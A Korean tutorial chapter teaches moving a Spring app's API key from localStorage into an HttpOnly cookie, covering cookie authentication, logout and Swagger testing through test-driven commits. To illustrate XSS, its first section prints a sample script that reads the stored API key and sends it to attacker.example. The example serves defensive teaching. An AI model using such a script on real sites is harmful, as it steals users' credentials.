# 3부. HttpOnly 쿠키

[← README](../README.md) · [← 2부](part2-login-authorization.md) · **3부** · [4부 →](part4-access-token.md)

로그인으로 받은 API key 를 브라우저가 어디에 보관해야 하는지 따져 봅니다. localStorage 에 두면 XSS 스크립트가 읽어 갈 수 있다는 문제에서 출발해, 서버가 API key 를 HttpOnly 쿠키로 내려주고, 인증할 때 Authorization header 와 쿠키를 둘 다 받도록 바꿉니다. 마지막으로 서버가 쿠키를 지워 주는 로그아웃과, 개발 중에 인증을 쉽게 시험하는 방법을 더합니다.

## 목차

| 단원 | 커밋 | 강의 | 주제 | 핵심 질문 |
|---|---|---|---|---|
| [10](#10-api-key-를-브라우저-어디에-둘까) | 없음 | 41 ~ 47강 | API key 를 브라우저 어디에 둘까 | localStorage 와 쿠키는 무엇이 다른가 |
| [11](#11-로그인하면-httponly-쿠키-발급) | 048 ~ 052 | 48 ~ 49강 | 로그인하면 HttpOnly 쿠키 발급 | 서버는 쿠키를 어떻게 만드나 |
| [12](#12-쿠키로도-인증하기) | 053 ~ 056 | 50 ~ 52강 | 쿠키로도 인증하기 | header 와 쿠키를 둘 다 받으려면 |
| [13](#13-로그아웃과-swagger-에서-인증하기) | 058 ~ 064 | 53 ~ 59강 | 로그아웃과 Swagger 에서 인증하기 | HttpOnly 쿠키는 누가 지우나 |
| [정리](#3부-정리) | 057, 078 | - | 3부 정리 | 남은 문제 |

각 단원은 **이 단원의 문제 → 핵심 개념 → 요청 흐름 → 다른 선택지 → 자주 하는 실수 → 커밋 → 복습 질문** 순서로 씁니다.

---

## 10. API key 를 브라우저 어디에 둘까

### 이 단원의 문제

2부까지 클라이언트는 로그인 응답 body 의 `apiKey` 를 받아 직접 보관하고, 요청마다 `Authorization: Bearer {apiKey}` header 를 붙였습니다. 브라우저에서 이 값을 어디에 둘지는 정하지 않았습니다. 보관 장소에 따라 로그인 유지와 보안이 크게 달라집니다. 이 단원은 코드 변경 없이 개념만 정리합니다.

### 핵심 개념

**보관 장소 세 가지**

| 장소 | 새로고침·브라우저 재시작 후 | 요청에 자동으로 붙나 | JavaScript 로 읽을 수 있나 |
|---|---|---|---|
| JavaScript 변수 | 사라짐 (다시 로그인) | 아니요 | 예 |
| localStorage | 남음 | 아니요 (직접 header 에 넣음) | 예 |
| 쿠키 | 만료 설정에 따름 | 예 (`Cookie` header) | 예, 단 HttpOnly 쿠키는 아니요 |

localStorage 에 두면 로그인 상태는 유지되지만, 요청마다 직접 header 를 붙여야 합니다.

```js
const apiKey = localStorage.getItem("apiKey");
await fetch("http://localhost:8080/api/v1/posts/1", {
  headers: { Authorization: `Bearer ${apiKey}` },
});
```

**XSS (Cross Site Scripting)**

공격자가 다른 사용자의 브라우저에서 자기 스크립트를 실행시키는 공격입니다. 대표적인 경로는 게시글 본문입니다. 본문에 `<script>` 를 넣었는데 화면이 이를 HTML 그대로 출력하면, 그 글을 여는 모든 사람의 브라우저에서 스크립트가 실행됩니다.

```html
<script>
  const apiKey = localStorage.getItem("apiKey");
  if (apiKey) new Image().src = `https://attacker.example/steal?apiKey=${apiKey}`;
</script>
```

이 스크립트는 그 사이트의 페이지 안에서 실행되므로 그 사이트의 localStorage 를 읽을 수 있습니다. 로그인한 사람이 글을 열 때마다 API key 가 공격자에게 넘어가고, 공격자는 그 회원으로 행세할 수 있습니다.

| 방어 | 내용 |
|---|---|
| 출력 escape | Thymeleaf `th:text`, React `{content}` 는 기본으로 `<` 를 `&lt;` 로 바꿔 출력. `th:utext`, `dangerouslySetInnerHTML` 은 escape 하지 않음 |
| 입력 필터링 | 허용한 태그만 남김. 본문 꾸미기(이미지, style)를 허용하면 필터에 허점이 생기기 쉬움 |
| CSP | 브라우저가 실행할 스크립트 출처를 제한 |
| 비밀 값을 JavaScript 가 못 읽게 보관 | **HttpOnly 쿠키** — 이 부에서 다루는 방법 |

필터링을 해도 허점은 생길 수 있습니다. 그래서 "스크립트가 실행되더라도 API key 는 못 읽게" 하는 방어를 따로 둡니다.

**쿠키**

서버가 응답의 `Set-Cookie` header 로 만들고, 브라우저가 저장했다가 그 서버로 가는 요청마다 `Cookie` header 로 자동으로 붙입니다.

```http
HTTP/1.1 200
Set-Cookie: apiKey=3f2b8c1e-...; Path=/; HttpOnly
```

```http
GET /api/v1/members/me
Cookie: apiKey=3f2b8c1e-...
```

| 비교 | 쿠키 | localStorage |
|---|---|---|
| 백엔드가 만들 수 있나 | 예 (`Set-Cookie`) | 아니요 |
| 요청에 자동 전송 | 예 | 아니요 |
| 용량 | 약 4KB | 약 5~10MB |
| 만료 | 설정 가능 | 지우기 전까지 남음 |
| XSS 스크립트가 읽을 수 있나 | HttpOnly 이면 아니요 | 예 |

프론트엔드와 백엔드의 origin 이 다르면 `fetch(url, { credentials: "include" })` 를 써야 쿠키가 함께 갑니다.

**HttpOnly 쿠키**

`HttpOnly` 속성이 붙은 쿠키는 `document.cookie` 로 읽을 수 없습니다. 그래도 브라우저는 요청마다 자동으로 보냅니다.

> HttpOnly 쿠키 = localStorage 의 유지 기능 + 자동 전송 + XSS 스크립트가 읽지 못함

**웹과 앱은 인증정보를 보내는 방식이 다르다**

| 클라이언트 | 인증정보 | 이유 |
|---|---|---|
| 웹 (브라우저) | 쿠키 | 브라우저가 저장·전송을 알아서 함 |
| 앱 (모바일, 데스크톱) | `Authorization` header | 브라우저가 아니라서 쿠키 저장·전송이 기본으로 동작하지 않는 경우가 많음 |

그래서 서버는 둘 다 받도록 만드는 것이 좋습니다. 11·12단원에서 이렇게 바꿉니다.

### 요청 흐름 (개념)

**localStorage 에 둔 API key 가 새는 과정**

```mermaid
sequenceDiagram
    participant A as 공격자
    participant S as 서버
    participant V as 로그인한 회원의 브라우저
    participant X as 공격자 서버

    A->>S: 글 작성 (본문에 script 포함, 필터 허점)
    V->>S: GET 5번 글
    S-->>V: 본문 HTML (script 그대로)
    Note over V: script 실행
    V->>V: localStorage.getItem("apiKey")
    V->>X: GET /steal?apiKey=...
    Note over A,X: 공격자가 그 회원으로 행세 가능
```

**HttpOnly 쿠키라면**

```mermaid
sequenceDiagram
    participant V as 로그인한 회원의 브라우저
    participant S as 서버
    participant X as 공격자 서버

    V->>S: GET 5번 글 (Cookie: apiKey=...)
    S-->>V: 본문 HTML (script 그대로)
    Note over V: script 실행
    V->>V: document.cookie
    Note over V: HttpOnly 쿠키는 보이지 않음
    V->>X: GET /steal?cookie= (apiKey 없음)
```

### 다른 선택지

| 방식 | 특징 |
|---|---|
| localStorage + `Authorization` header | 구현이 쉽고 CSRF 걱정이 없음. 대신 XSS 에 API key 가 그대로 노출 |
| sessionStorage | 탭을 닫으면 사라짐. XSS 노출은 localStorage 와 같음 |
| HttpOnly 쿠키 (이 프로젝트) | XSS 가 값을 읽지 못함. 대신 자동 전송 때문에 CSRF 를 막아야 함 |
| 메모리(변수) + 새로고침 때 재발급 | 값이 디스크에 남지 않음. 재발급 수단(다른 토큰)이 따로 필요 |

### 자주 하는 실수

- HttpOnly 쿠키면 XSS 가 무해하다고 생각하기. 스크립트가 값을 읽지는 못하지만, 피해자 브라우저에서 `fetch` 를 보내면 쿠키가 자동으로 붙어 그 회원으로 요청할 수 있습니다. XSS 자체를 막는 방어(escape, 필터링, CSP)는 여전히 필요합니다.
- 본문 꾸미기를 허용하려고 출력 escape 를 끄고, 필터링만 믿기.
- 쿠키는 자동으로 간다는 점만 보고 앱 클라이언트도 쿠키로 인증하게 만들기.

### 커밋

이 단원은 개념 강의라 커밋이 없습니다.

### 복습 질문

<details>
<summary>localStorage 에 둔 API key 를 XSS 스크립트가 읽을 수 있는 이유는?</summary>

삽입된 스크립트도 그 사이트의 페이지 안에서 실행되므로, 그 사이트의 localStorage 에 접근할 수 있습니다.
</details>

<details>
<summary>HttpOnly 쿠키는 JavaScript 로 읽을 수 없는데, 인증정보로 어떻게 쓰이나?</summary>

브라우저가 요청마다 `Cookie` header 에 자동으로 붙여 보냅니다. 서버는 그 header 에서 값을 읽습니다.
</details>

<details>
<summary>서버가 Authorization header 와 쿠키를 둘 다 받아야 하는 이유는?</summary>

웹은 쿠키가 편하고 안전하지만, 앱은 쿠키가 기본으로 동작하지 않는 경우가 많아 header 를 씁니다. 둘 다 받으면 같은 API 를 웹과 앱이 함께 쓸 수 있습니다.
</details>

---

## 11. 로그인하면 HttpOnly 쿠키 발급

### 이 단원의 문제

로그인 응답은 body 에 `apiKey` 를 담을 뿐이라, 브라우저에 쿠키로 저장할 방법이 없습니다. 서버가 로그인 성공 응답에 `Set-Cookie` header 를 붙이도록 바꿉니다.

### 핵심 개념

**`HttpServletRequest` 와 `HttpServletResponse`**

Spring MVC 는 요청마다 한 쌍을 만듭니다. `HttpServletRequest` 는 받은 편지(요청), `HttpServletResponse` 는 보낼 편지(응답)입니다. 쿠키를 만드는 것은 응답에 `Set-Cookie` header 를 쓰는 일이므로 `HttpServletResponse` 를 씁니다.

```java
response.addCookie(new Cookie("apiKey", member.getApiKey()));
```

`HttpServletResponse` 도 `HttpServletRequest` 처럼 다른 bean 에 주입하면 현재 요청의 응답으로 위임하는 proxy 가 들어갑니다. 그래서 singleton `Rq` 가 응답도 다룰 수 있습니다.

**쿠키 속성**

| 속성 | 뜻 | 지정하지 않으면 |
|---|---|---|
| `Path` | 이 경로 아래 요청에만 쿠키를 보냄 | 쿠키를 만든 요청 경로의 디렉터리. `/api/v1/members/login` 이면 `/api/v1/members` 라서 `/api/v1/posts` 요청에는 안 감 |
| `HttpOnly` | JavaScript 로 읽을 수 없음 | 읽을 수 있음 |
| `Max-Age` / `Expires` | 만료 시간 | 세션 쿠키: 브라우저를 닫으면 사라짐 |
| `Domain` | 이 도메인(과 하위 도메인)에 보냄 | 쿠키를 만든 호스트에만 |
| `Secure` | HTTPS 요청에만 보냄 | HTTP 에도 보냄 |
| `SameSite` | 다른 사이트에서 시작된 요청에도 보낼지 | 브라우저 기본값에 따름 |

이 단원에서는 `Path=/` 와 `HttpOnly` 를 설정합니다.

### 요청 흐름 (052 기준)

**주고받는 메시지**

```http
POST /api/v1/members/login
Content-Type: application/json

{"username": "user1", "password": "1234"}
```

```http
HTTP/1.1 200
Set-Cookie: apiKey=3f2b8c1e-...; Path=/; HttpOnly
Content-Type: application/json

{"resultCode": "200-1", "msg": "유저1님 환영합니다.", "data": {"item": {...}, "apiKey": "3f2b8c1e-..."}}
```

body 의 `apiKey` 는 앱 클라이언트를 위해 그대로 둡니다.

**서버 안의 흐름**

```mermaid
sequenceDiagram
    participant B as Browser
    participant MC as ApiV1MemberController
    participant MS as MemberService
    participant RQ as Rq
    participant RS as HttpServletResponse proxy

    B->>MC: POST /api/v1/members/login
    MC->>MS: findByUsername("user1")
    MS-->>MC: member
    Note over MC: 비밀번호 확인 (실패면 401-1 / 401-2)
    MC->>RQ: setCookie("apiKey", member.getApiKey())
    Note over RQ: new Cookie, setPath("/"), setHttpOnly(true)
    RQ->>RS: addCookie(cookie)
    Note over RS: 현재 요청의 응답으로 위임
    MC-->>B: 200 + Set-Cookie (apiKey, Path=/, HttpOnly)
    Note over B: 쿠키 저장 (JavaScript 로는 못 읽음)
```

### 다른 선택지

| 선택 | 이 프로젝트 | 다른 방식 |
|---|---|---|
| 쿠키 만들기 | `jakarta.servlet.http.Cookie` + `addCookie` | Spring 의 `ResponseCookie.from(...).sameSite("Lax").build()` 를 `Set-Cookie` header 로 추가. `SameSite` 같은 속성을 쓰기 편함 |
| 응답 객체 얻기 | `Rq` 가 주입받음 | 컨트롤러 메서드 파라미터 `HttpServletResponse response` (049 방식) |
| body 의 `apiKey` | 그대로 둠 (앱용) | 웹 전용 API 라면 body 에서 빼서 JavaScript 에 노출하지 않음 |

### 자주 하는 실수

- `Path` 를 빼먹기. 쿠키가 `/api/v1/members` 아래로만 가서 글 API 에서 인증이 안 되는데, 원인을 찾기 어렵습니다.
- 쿠키를 만든 뒤에도 프론트엔드가 body 의 `apiKey` 를 localStorage 에 저장하기. HttpOnly 로 숨긴 의미가 없어집니다.
- MockMvc 테스트에서 쿠키 값만 확인하기. `Path`, `HttpOnly` 처럼 보안에 관련된 속성도 테스트로 고정해야 실수로 빠지지 않습니다.

### 커밋

#### 048 🔴 로그인하면 apiKey 쿠키가 생기는지 테스트
**48강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/048) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/048)

로그인 테스트에 응답 쿠키 확인을 추가했습니다.

```java
.andExpect(result -> {
    Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
    assertThat(apiKeyCookie).isNotNull();
    assertThat(apiKeyCookie.getValue()).isEqualTo(member.getApiKey());
});
```

- `result.getResponse()` 는 MockMvc 가 기록한 응답이고, `getCookie(name)` 으로 `addCookie` 된 쿠키를 꺼낼 수 있습니다.

**테스트** `로그인`: 응답에 `apiKey` 쿠키가 있고 값이 user1 의 API key 와 같은지 확인합니다. 아직 쿠키를 만들지 않으므로 실패합니다.

#### 049 🟢 로그인에 성공하면 apiKey 쿠키를 만듦
**48강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/049) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/049)

`login` 이 `HttpServletResponse` 를 파라미터로 받아 쿠키를 붙입니다.

```java
public RsData<MemberLoginResBody> login(
        @RequestBody @Valid MemberLoginReqBody reqBody,
        HttpServletResponse response
) {
    ...
    response.addCookie(new Cookie("apiKey", member.getApiKey()));
```

- 비밀번호 확인이 끝난 뒤에 쿠키를 만듭니다. 실패하면 예외가 먼저 나가므로 쿠키가 생기지 않습니다.

**테스트** 048 의 `로그인` 이 통과해 전체 28개 통과.

#### 050 🔵 쿠키를 만드는 코드를 Rq.setCookie 로 옮김
**48강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/050) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/050)

```java
// 이전 (ApiV1MemberController.login)
response.addCookie(new Cookie("apiKey", member.getApiKey()));

// 이후
rq.setCookie("apiKey", member.getApiKey());

// Rq
private final HttpServletResponse resp;

public void setCookie(String name, String value) {
    resp.addCookie(new Cookie(name, value));
}
```

- `Rq` 가 `HttpServletResponse` 도 주입받습니다. 요청을 읽는 일(`getActor`)과 응답에 쓰는 일(`setCookie`)이 모두 `Rq` 에 있습니다.
- `login` 의 `HttpServletResponse response` 파라미터가 사라졌습니다.

**테스트** 28개 그대로 통과. singleton `Rq` 가 쓴 쿠키가 로그인 응답에 실려, 주입된 `HttpServletResponse` 도 현재 요청의 응답을 가리킨다는 것을 확인합니다.

#### 051 🔴 apiKey 쿠키에 path=/ 와 HttpOnly 를 기대하는 테스트
**49강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/051) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/051)

```java
assertThat(apiKeyCookie.getPath()).isEqualTo("/");
assertThat(apiKeyCookie.isHttpOnly()).isTrue();
```

**테스트** `로그인`: 쿠키의 `path` 가 `/`, `HttpOnly` 가 `true` 인지 확인합니다. 지금 쿠키는 둘 다 설정되지 않아 실패합니다.

#### 052 🟢 apiKey 쿠키에 path=/ 와 HttpOnly 를 설정
**49강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/052) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/052)

```java
public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    cookie.setPath("/");
    cookie.setHttpOnly(true);

    resp.addCookie(cookie);
}
```

- 050 에서 쿠키 만드는 곳을 `Rq` 하나로 모았기 때문에 `Rq` 만 고쳤습니다.
- 응답 header 는 `Set-Cookie: apiKey=...; Path=/; HttpOnly` 가 됩니다.

**테스트** 051 의 `로그인` 이 통과해 전체 28개 통과.

### 복습 질문

<details>
<summary>쿠키에 <code>Path</code> 를 지정하지 않으면 글 작성 요청에 쿠키가 가나?</summary>

가지 않습니다. 기본 path 는 쿠키를 만든 요청 경로의 디렉터리(`/api/v1/members`)라서 `/api/v1/posts` 요청에는 붙지 않습니다.
</details>

<details>
<summary>singleton <code>Rq</code> 가 <code>HttpServletResponse</code> 필드에 쿠키를 넣어도 다른 요청의 응답에 섞이지 않는 이유는?</summary>

주입된 `HttpServletResponse` 는 proxy 이고, 호출할 때마다 현재 스레드의 요청에 해당하는 응답으로 위임합니다.
</details>

<details>
<summary>로그인 응답 body 에 <code>apiKey</code> 를 남겨 둔 이유와 그 위험은?</summary>

앱 클라이언트는 쿠키 대신 body 의 값을 header 에 넣어 씁니다. 대신 웹 프론트엔드가 이 값을 localStorage 에 저장하면 HttpOnly 쿠키를 쓰는 의미가 없어집니다.
</details>

---

## 12. 쿠키로도 인증하기

### 이 단원의 문제

브라우저는 로그인 뒤 모든 요청에 `Cookie: apiKey=...` 를 자동으로 붙입니다(50강). 그런데 `Rq.getActor()` 는 `Authorization` header 만 보므로, 쿠키만 보낸 요청은 401 입니다. header 가 없으면 쿠키에서 API key 를 찾도록 바꿉니다.

### 핵심 개념

**어디서 API key 를 꺼내나**

| 요청 | 꺼내는 곳 | 실패하면 |
|---|---|---|
| `Authorization` header 가 있음 | header (`Bearer ` 뒤) | `Bearer ` 형식이 아니면 401-2 |
| header 없음 | `apiKey` 쿠키 | 쿠키도 없으면 401-1 |
| 꺼낸 key 로 회원을 못 찾음 | - | 401-3 |

header 를 먼저 봅니다. 앱 요청은 이전과 똑같이 동작하고, 웹 요청은 쿠키만으로 인증됩니다. header 가 있으면 쿠키는 보지 않으므로, header 가 잘못됐으면 쿠키가 맞아도 401-2 입니다.

**인증 실패 응답 다시 정리**

| 상황 | 2부까지 | 12단원 이후 |
|---|---|---|
| header 도 쿠키도 없음 | 401 `401-1` `Authorization 헤더가 존재하지 않습니다.` | 401 `401-1` `로그인 후 이용해주세요.` |
| header 가 `Bearer ` 형식이 아님 | 401 `401-2` | 401 `401-2` (같음) |
| 없는 key | 401 `401-3` | 401 `401-3` (header, 쿠키 모두) |

쿠키도 인증정보가 되었으므로 "Authorization 헤더가 존재하지 않습니다." 는 더 이상 정확한 설명이 아닙니다.

**`getCookies()` 는 null 을 줄 수 있다**

`HttpServletRequest.getCookies()` 는 쿠키가 하나도 없으면 빈 배열이 아니라 `null` 을 돌려줍니다. 바로 `Arrays.stream(...)` 에 넣으면 `NullPointerException` 이 납니다. 054 는 삼항 연산자로, 055 는 `Optional.ofNullable(...).orElse(new Cookie[0])` 로 처리합니다.

### 요청 흐름 (056 기준)

**주고받는 메시지**

```http
GET /api/v1/members/me
Cookie: apiKey=3f2b8c1e-...
```

```http
HTTP/1.1 200
Content-Type: application/json

{"resultCode": "200-1", "msg": "유저1님의 정보입니다.", "data": {"id": 3, ...}}
```

```http
GET /api/v1/members/me
```

```http
HTTP/1.1 401
Content-Type: application/json

{"resultCode": "401-1", "msg": "로그인 후 이용해주세요.", "data": null}
```

**서버 안의 흐름**

```mermaid
sequenceDiagram
    participant C as Client
    participant MC as ApiV1MemberController
    participant RQ as Rq
    participant MS as MemberService
    participant H as GlobalExceptionHandler

    C->>MC: GET /api/v1/members/me
    MC->>RQ: rq.getActor()
    RQ->>RQ: getHeader("Authorization", "")
    alt header 있음 (앱)
        alt "Bearer " 로 시작하지 않음
            RQ-->>H: ServiceException 401-2
            H-->>C: 401 401-2
        else Bearer {key}
            Note over RQ: apiKey = "Bearer " 뒤
        end
    else header 없음 (웹)
        RQ->>RQ: getCookieValue("apiKey", "")
    end
    alt apiKey 가 비어 있음
        RQ-->>H: ServiceException 401-1
        H-->>C: 401 401-1
    else apiKey 있음
        RQ->>MS: findByApiKey(apiKey)
        alt 회원 없음
            RQ-->>H: ServiceException 401-3
            H-->>C: 401 401-3
        else 회원 있음
            RQ-->>MC: actor
            MC-->>C: 200 200-1
        end
    end
```

컨트롤러는 바뀌지 않았습니다. 인증정보를 어디서 꺼내는지는 `Rq` 안의 일이라, 글·댓글·회원 API 가 모두 쿠키 인증을 함께 얻습니다.

### 다른 선택지

| 선택 | 이 프로젝트 | 다른 방식 |
|---|---|---|
| header 와 쿠키 순서 | header 우선 | 쿠키 우선. 브라우저가 옛 쿠키를 계속 보내면 앱이 넣은 header 가 무시될 수 있어 보통 header 를 먼저 봄 |
| 쿠키 읽기 | `req.getCookies()` 를 직접 순회 | 컨트롤러 파라미터 `@CookieValue(name = "apiKey", required = false) String apiKey` |
| 기본값 표현 | 빈 문자열 `""` | `Optional<String>` 을 돌려줌 |

### 자주 하는 실수

- `req.getCookies()` 의 null 을 확인하지 않기. 쿠키가 없는 첫 요청에서 500 이 납니다.
- header 와 쿠키 중 어느 것을 먼저 볼지 정하지 않거나 테스트하지 않기. 053 의 "둘 다 있으면 header 우선" 테스트가 이 규칙을 고정합니다.
- 쿠키로 인증한다는 것은 브라우저가 알아서 인증정보를 보낸다는 뜻이라는 점을 놓치기. 다른 사이트가 만든 요청에도 쿠키가 붙을 수 있어(CSRF), 상태를 바꾸는 API 는 따로 방어가 필요합니다.

### 커밋

#### 053 🔴 apiKey 쿠키로도 인증되는지 테스트
**51강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/053) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/053)

`ApiV1MemberControllerTest` 에 2개를 추가하고, 401-1 메시지 기대값 2곳을 바꿨습니다.

```java
mvc.perform(
        get("/api/v1/members/me")
                .cookie(new Cookie("apiKey", actor.getApiKey()))
)
```

**테스트**
- `내 정보, apiKey 쿠키로 인증`(새 테스트): header 없이 user1 의 `apiKey` 쿠키만 보냄 → 200 `200-1`, `data.id` 가 user1. 지금은 401-1 이라 실패합니다.
- `내 정보, Authorization 헤더와 apiKey 쿠키가 둘 다 있으면 헤더가 우선`(새 테스트): header 는 user1, 쿠키는 user2 → `data.id` 가 user1. 지금도 header 만 보므로 통과합니다. 054 에서 쿠키를 읽게 된 뒤에도 이 규칙이 유지되는지 지키는 테스트입니다.
- `내 정보, 인증정보가 없으면 401-1`, `글 작성, without Authorization header`: 메시지를 `로그인 후 이용해주세요.` 로 기대. 실패합니다.

실패 3개, 전체 30개.

#### 054 🟢 Authorization 헤더가 없으면 apiKey 쿠키로 인증
**51강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/054) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/054)

```java
// 이전
if (headerAuthorization == null || headerAuthorization.isBlank())
    throw new ServiceException("401-1", "Authorization 헤더가 존재하지 않습니다.");
...
String apiKey = headerAuthorization.substring("Bearer ".length()).trim();

// 이후
String apiKey;

if (headerAuthorization != null && !headerAuthorization.isBlank()) {
    if (!headerAuthorization.startsWith("Bearer "))
        throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

    apiKey = headerAuthorization.substring("Bearer ".length()).trim();
} else {
    apiKey = req.getCookies() == null ?
            "" :
            Arrays.stream(req.getCookies())
                    .filter(cookie -> "apiKey".equals(cookie.getName()))
                    .map(Cookie::getValue)
                    .findFirst()
                    .orElse("");
}

if (apiKey.isBlank())
    throw new ServiceException("401-1", "로그인 후 이용해주세요.");
```

- header 가 없을 때 바로 401 을 던지지 않고, 쿠키에서 한 번 더 찾습니다.
- 401-1 판단이 "header 가 없다"에서 "header 와 쿠키 어디에서도 key 를 꺼내지 못했다"로 바뀌었습니다.

**테스트** 053 의 실패 3개가 통과해 전체 30개 통과(회원 9, 글 14, 댓글 7).

#### 055 🔵 쿠키 값 찾는 코드를 getCookieValue 로 뽑아냄
**52강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/055) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/055)

```java
// getActor() 안
apiKey = getCookieValue("apiKey", "");

private String getCookieValue(String name, String defaultValue) {
    return Arrays.stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))
            .filter(cookie -> name.equals(cookie.getName()))
            .map(Cookie::getValue)
            .filter(value -> value != null && !value.isBlank())
            .findFirst()
            .orElse(defaultValue);
}
```

- 삼항 연산자의 null 체크를 `Optional.ofNullable(...).orElse(new Cookie[0])` 로 바꿨습니다. 쿠키가 없으면 빈 배열을 순회하므로 바로 기본값이 나옵니다.
- 값이 빈 쿠키(`apiKey=`)는 건너뜁니다.
- `getActor()` 에는 "header 가 없으면 쿠키"라는 판단만 남았습니다.

**테스트** 30개 그대로 통과. `내 정보, 인증정보가 없으면 401-1` 은 쿠키가 하나도 없는 요청이라, `getCookies()` 가 null 일 때 기본값으로 처리되는 것을 확인합니다.

#### 056 🔵 헤더 읽는 코드를 getHeader 로 뽑아냄
**52강** · [이 시점의 코드](https://github.com/tbafe26/p-14182-2/tree/056) · [변경 내용](https://github.com/tbafe26/p-14182-2/commit/056)

```java
// 이전
String headerAuthorization = req.getHeader("Authorization");
if (headerAuthorization != null && !headerAuthorization.isBlank()) {

// 이후
String headerAuthorization = getHeader("Authorization", "");
if (!headerAuthorization.isBlank()) {

private String getHeader(String name, String defaultValue) {
    return Optional
            .ofNullable(req.getHeader(name))
            .filter(headerValue -> !headerValue.isBlank())
            .orElse(defaultValue);
}
```

- header 와 쿠키를 같은 모양(`이름, 기본값`)으로 읽게 되어, `getActor()` 에서 null 체크가 사라졌습니다.

**테스트** 30개 그대로 통과. header 가 없는 쿠키 인증, header 우선, `Bearer` 형식 오류 테스트가 리팩터링 뒤에도 같은 결과를 냅니다.

### 복습 질문

<details>
<summary>header 와 쿠키에 서로 다른 회원의 key 가 있으면 누구로 인증되나?</summary>

header 의 회원입니다. `getActor()` 는 header 가 있으면 쿠키를 보지 않습니다.
</details>

<details>
<summary><code>Authorization: Token xxx</code> header 와 올바른 <code>apiKey</code> 쿠키를 같이 보내면?</summary>

401-2 입니다. header 가 있으므로 header 만 보고, 형식이 틀려서 실패합니다.
</details>

<details>
<summary>054 이후 컨트롤러를 하나도 고치지 않았는데 글 작성도 쿠키로 인증되는 이유는?</summary>

모든 컨트롤러가 `rq.getActor()` 로 인증하고, 인증정보를 꺼내는 방법은 `Rq` 안에만 있기 때문입니다.
</details>

---

## 13. 로그아웃과 Swagger 에서 인증하기

### 이 단원의 문제

12단원까지 쿠키로 로그인하는 길은 열렸지만, 쓰다 보면 세 가지가 불편합니다.

- 개발 중에 API 를 시험할 때마다 회원의 UUID API key 를 찾아 복사해야 합니다.
- `apiKey` 쿠키는 HttpOnly 라서 프론트엔드의 JavaScript 로 지울 수 없습니다. 로그아웃할 방법이 없습니다.
- Swagger UI 에서는 로그인 API 를 부르면 쿠키가 생겨 그다음 요청이 인증됩니다(56강). 하지만 앱처럼 `Authorization` header 로 보내는 경우는 시험할 수 없습니다.

### 핵심 개념

**샘플 데이터는 profile 에 따라 다르게**

샘플 회원 5명의 API key 를 username 과 같게 바꾸면 `Authorization: Bearer user1` 만으로 user1 이 됩니다. 개발에는 편하지만, 운영 서버에서 이렇게 되면 `Bearer admin` 을 아는 사람은 누구나 관리자입니다. 그래서 지금 실행 중인 profile 이 `prod` 가 아닐 때만 바꿉니다.

| profile | 언제 | 샘플 회원 API key |
|---|---|---|
| `dev` | `./gradlew bootRun` (기본값) | username 과 같음 |
| `test` | 테스트 (`@ActiveProfiles("test")`) | username 과 같음 |
| `prod` | 운영 배포 | UUID 그대로 |

`AppConfig` 는 Spring 의 `Environment` 를 static 필드에 담아 두고 `AppConfig.isProd()` 처럼 어디서든 물어볼 수 있게 합니다. 빈을 주입받을 수 없는 곳(엔티티, static 메서드)에서도 쓰기 위해서입니다.

**쿠키는 덮어써서 지운다**

서버가 브라우저의 쿠키를 직접 지우는 명령은 없습니다. 대신 이름·Path(·Domain)가 같은 쿠키를 `Max-Age=0` 으로 다시 보내면, 브라우저는 "지금 만료된 쿠키"로 보고 지웁니다.

| 속성 | 발급할 때 (로그인) | 지울 때 (로그아웃) |
|---|---|---|
| 값 | API key | 빈 문자열 |
| `Path` | `/` | `/` (같아야 함) |
| `HttpOnly` | 붙임 | 붙임 |
| `Max-Age` | 없음 (세션 쿠키) | `0` |

`Path` 가 다르면 브라우저는 다른 쿠키로 보고, 원래 쿠키는 그대로 남습니다.

**로그아웃은 브라우저에서 key 를 치울 뿐이다**

쿠키를 지워도 서버의 API key 는 그대로 유효합니다. 다른 곳에 복사해 둔 key, 응답 body 로 받은 key 는 로그아웃 뒤에도 계속 쓸 수 있습니다.

**Swagger 의 Authorize 버튼**

`@SecurityScheme(name = "bearerAuth", type = HTTP, scheme = "bearer")` 는 OpenAPI 문서에 "이 API 는 HTTP Bearer 인증을 쓴다"는 정의를 넣습니다. 컨트롤러에 `@SecurityRequirement(name = "bearerAuth")` 를 붙이면 그 API 들에 자물쇠 아이콘이 생기고, Swagger UI 의 **Authorize** 에 넣은 값이 요청마다 `Authorization: Bearer {값}` 으로 붙습니다.

### 요청 흐름 (064 기준)

**주고받는 메시지**

```http
DELETE /api/v1/members/logout
Cookie: apiKey=user1
```

```http
HTTP/1.1 200
Set-Cookie: apiKey=; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:10 GMT; Path=/; HttpOnly
Content-Type: application/json

{"resultCode": "200-1", "msg": "로그아웃 되었습니다.", "data": null}
```

`Expires` 는 `Max-Age` 를 모르는 오래된 브라우저를 위해 Tomcat 이 함께 붙이는 과거 날짜입니다.

**Swagger 로 글 쓰기 (58강)**

```mermaid
sequenceDiagram
    participant S as Swagger UI
    participant B as 브라우저 쿠키 저장소
    participant MC as ApiV1MemberController
    participant PC as ApiV1PostController
    participant RQ as Rq

    S->>MC: POST /api/v1/members/login (user1, 1234)
    MC-->>S: 200 + Set-Cookie apiKey=user1
    S->>B: apiKey 쿠키 저장
    S->>PC: POST /api/v1/posts (Cookie apiKey=user1 자동 첨부)
    PC->>RQ: rq.getActor()
    RQ-->>PC: user1 (header 없음, 쿠키로 찾음)
    PC-->>S: 201 201-1
